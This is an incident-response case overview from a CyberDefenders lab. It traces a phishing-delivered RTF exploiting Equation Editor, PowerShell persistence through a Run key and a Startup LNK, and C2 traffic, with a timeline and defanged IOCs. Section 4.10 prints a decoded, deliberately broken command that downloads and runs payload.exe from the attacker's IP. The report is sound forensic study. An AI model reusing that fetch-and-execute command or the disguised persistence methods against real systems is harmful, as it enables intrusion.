# Investigation Report – Case 004: Office RTF (Equation Editor) → PowerShell Persistence → C2

**Document Type:** Case Overview  
**Case Title:** Office RTF (Equation Editor) → PowerShell Persistence → C2  
**Case ID:** 004-office-rtf-eqn-editor-powershell-c2  
**Documentation Started:** 2026-01-25  
**Documentation Last Updated:** 2026-10-03  
**Author:** Ryan Valera  
**Time Standard:** UTC  
**Source Platform:** CyberDefenders CyberRange  

## Case Contents

### Analysis

- [Overview](analysis/README.md)
- [Sysmon Filters](analysis/sysmon-filters.md)

### Case Notes

- [Investigation Log](case-notes/investigation-log.md)
- [Timeline](case-notes/timeline.md)

### Evidence Metadata

- [Artifacts of Interest](evidence-metadata/artifacts-of-interest.md)
- [Evidence Sources](evidence-metadata/evidence-sources.md)

### Scripts

- [Overview](scripts/README.md)
- [Edge SQL Queries](scripts/edge-sql-queries.sql)
- [MFTECmd Command](scripts/mftecmd-command.txt)

### Reports

- [Final Report](reports/final-report.md)

## 1. Overview

### Objective
Determine initial access, exploit chain, execution, persistence mechanisms, and C2 details associated with a malicious RTF delivered via a spoofed Microsoft 365 portal.

### Scenario Summary
This section presents CyberRange-supplied scenario context. Statements in it should not be read as independently observed telemetry unless corroborated elsewhere in the completed case record.

AlphaFinance Group detected suspicious activity after a finance employee accessed a spoofed Microsoft 365 portal. Shortly after, unusual PowerShell activity, persistence mechanisms (Run key + Startup folder), and outbound encrypted traffic to an external host were observed. This investigation analyzes disk and host telemetry artifacts to confirm attacker tradecraft and identify key indicators.

### Key Focus Areas
- Disk forensics (NTFS $MFT, Zone.Identifier ADS, LNK artifacts)
- Host-based execution tracing (Sysmon process + network telemetry)
- Registry persistence validation (NTUSER.DAT Run key)
- C2 identification (external host and the destination ports recorded in Sysmon EID 3)

## 2. Environment & Tools Used

### Environment Description
- Evidence provided via CyberDefenders CyberRange artifact collection
- Targeted user: `harrisr`
- Host context observed in logs: `WIN-DMZ0\harrisr`

### Tools & Frameworks (Observed/Used)
- **MFTECmd** (Eric Zimmerman) + **Timeline Explorer**
- **Registry Explorer** (registry hive parsing)
- **KAPE** (artifact collection paths observed)
- **Sysmon** (Event IDs 1, 3, 11, 13 via event log viewer)
- Microsoft Edge artifacts (History/Default SQLite parsing)
- MITRE ATT&CK technique references present in Sysmon telemetry

## 3. Evidence Collected

### Evidence Sources (as provided by the CyberRange)
- Edge profile/history SQLite databases:
  - `...\Users\harrisr\AppData\Local\Microsoft\Edge\User Data\Default\`
  - `...\Users\harrisr\AppData\Local\Microsoft\Edge\User Data\Default\History`
- NTFS Master File Table:
  - `...\Artifacts\C\$MFT`
- Registry hives:
  - `...\Windows\System32\config\SAM`
  - `...\Users\harrisr\NTUSER.DAT`
  - `SOFTWARE` hive (provided as `SOFTWARE_clean`)
- Sysmon event logs (process, network, registry, file creation events)

## 4. Analysis & Findings

### 4.1 Phishing Portal Accessed (Defanged) (Q1)

- URL: `hxxp[://]supportmlcrosoft[.]zapto[.]org[ / ]`
- Access time: `2025-05-23 10:52:59 UTC`

### 4.2 Malicious Document Downloaded (Q2, Q3)

- File: `Financial_Report.rtf`
- Download time: `2025-05-23 10:53:22 UTC`

### 4.3 Zone.Identifier (Mark-of-the-Web) Confirms Internet Origin (Defanged)

- Referrer (defanged): `hxxp[://]supportmlcrosoft[.]zapto[.]org[ / ]`
- Host (defanged): `hxxp[://]supportmlcrosoft[.]zapto[.]org[ / ]...Financial_Report[.]rtf`

### 4.4 Timeline Reconstruction (UTC) (Q11)

- `2025-05-23 10:52:59` — User visited phishing portal (defanged URL above)
- `2025-05-23 10:53:22` — `Financial_Report.rtf` downloaded to `C:\Users\harrisr\Downloads\`
- `2025-05-23 10:53:22` — Zone.Identifier indicates internet origin and referrer URL
- `2025-05-23 10:53:53` — Outbound network connection from `regsvr32.exe` to `63[.]176[.]96[.]97:8080` (Sysmon EID 3)
- `2025-05-23 10:54:02` — Outbound PowerShell network connection to external host on TCP port `4444` (Sysmon EID 3)
- `2025-05-23 10:59:18` — Discovery commands observed: `netstat` (Sysmon EID 1)
- `2025-05-23 10:59:33` — Discovery commands observed: `ping 8[.]8[.]8[.]8` (Sysmon EID 1)
- `2025-05-23 10:59:48` — Discovery commands observed: `ipconfig /all` (Sysmon EID 1)
- `2025-05-23 11:15:43` — Script created in `%TEMP%` (MFT timeline)
- `2025-05-23 11:17:44` — Hidden execution via `cmd.exe` launching a PowerShell script (Sysmon EID 1)
- `2025-05-23 11:17:50` — Run key persistence created (Sysmon EID 13)
- `2025-05-23 11:17:51` — Startup persistence created: `WindowsUpdate.lnk` (Sysmon EID 11)

### 4.5 User Accounts Present (Q4)

- `Administrator`
- `harrisr`
- `IT_Helpdesk`

### 4.6 Client-Side Applications (Q5)

**Applications of Interest:**
- Microsoft Office
- Google Chrome (installed but not implicated)

Source: [Investigation Log](case-notes/investigation-log.md).

### 4.7 Exploited Software (Q6, Q7)

- Product: Microsoft Office
- Version: `15.0.4420.1017` (observed — SOFTWARE hive)
- Exploit attribution: Word → Equation Editor (`EQNEDT32.EXE`), `CVE-2017-11882` — range-reported; the completed Q/A record contains no `WINWORD.EXE` or `EQNEDT32.EXE` process record establishing that sequence independently

### 4.8 Script Creation (Defanged) (Q8)

- Script created:
  - `C:\Users\harrisr\AppData\Local\Temp\msupdate.ps1`
  - Created: `2025-05-23 11:15:43 UTC` (MFT)

### 4.9 Range-Characterized Process Spoofing (Q9)

- Range-characterized process spoofing:
  - Range-recorded spoofed-process PID: `13852`, which also appears in the surviving Sysmon record as the parent PID of the `cmd.exe` process

### 4.10 Encoded Persistence Command Decoded (Defanged) (Q10)

**Encoded persistence command decoded (DEFANGED / non-executable representation):**
```
$env:TEMP -> destination directory named in the encoded command
$fileName = "msupdate-<random4>.exe"

Inv0ke-WebReque st -Uri "hxxp[://]63[.]176[.]96[.]97[ / ]payload[.]exe" -OutFile "<TEMP>\<fileName>"
St art-Proce ss "<TEMP>\<fileName>"
```

Note: command keywords are deliberately broken to prevent copy/paste execution or AV triggers.

### 4.11 Registry Run Key Persistence (Q12)

- Registry Run Key
- Path: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`
- Value name: Microsoft Update Assistant

### 4.12 Startup Folder Persistence (Q13)

- Startup Folder
- File: `WindowsUpdate.lnk`
- Path: `C:\Users\harrisr\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\WindowsUpdate.lnk`

### 4.13 Network Analysis (Defanged) (Q14, Q15)

External host (C2):
`63[.]176[.]96[.]97`

Observed ports:
- Primary: `4444`
- Additional observed: `8080` (associated with regsvr32.exe network event)

## 5. Indicators of Compromise (IOCs) — DEFANGED

The canonical IOC record for this case is the IOC Collection in
`evidence-metadata/`. Entries below are summarized from it.

**Observed in preserved artifacts**
- `hxxp[://]supportmlcrosoft[.]zapto[.]org[ / ]`
- `Financial_Report.rtf`
- `msupdate.ps1`
- `WindowsUpdate.lnk`
- `63[.]176[.]96[.]97:4444`
- `63[.]176[.]96[.]97:8080`

**Named in the decoded persistence command; disk presence not established**
- `hxxp[://]63[.]176[.]96[.]97[ / ]payload[.]exe`
- `msupdate-<random4>.exe`

## 6. Notes / Limitations
- Evidence is limited to the CyberRange artifact paths recorded in this case; full disk images and PCAPs were not part of the provided evidence set.
- All timestamps recorded in UTC unless the CyberRange evidence explicitly states otherwise.
- Defanging was applied to all IOCs and script/command representations to prevent EDR/AV triggers in a public repo.

## 7. Case Status

**Status:** Complete
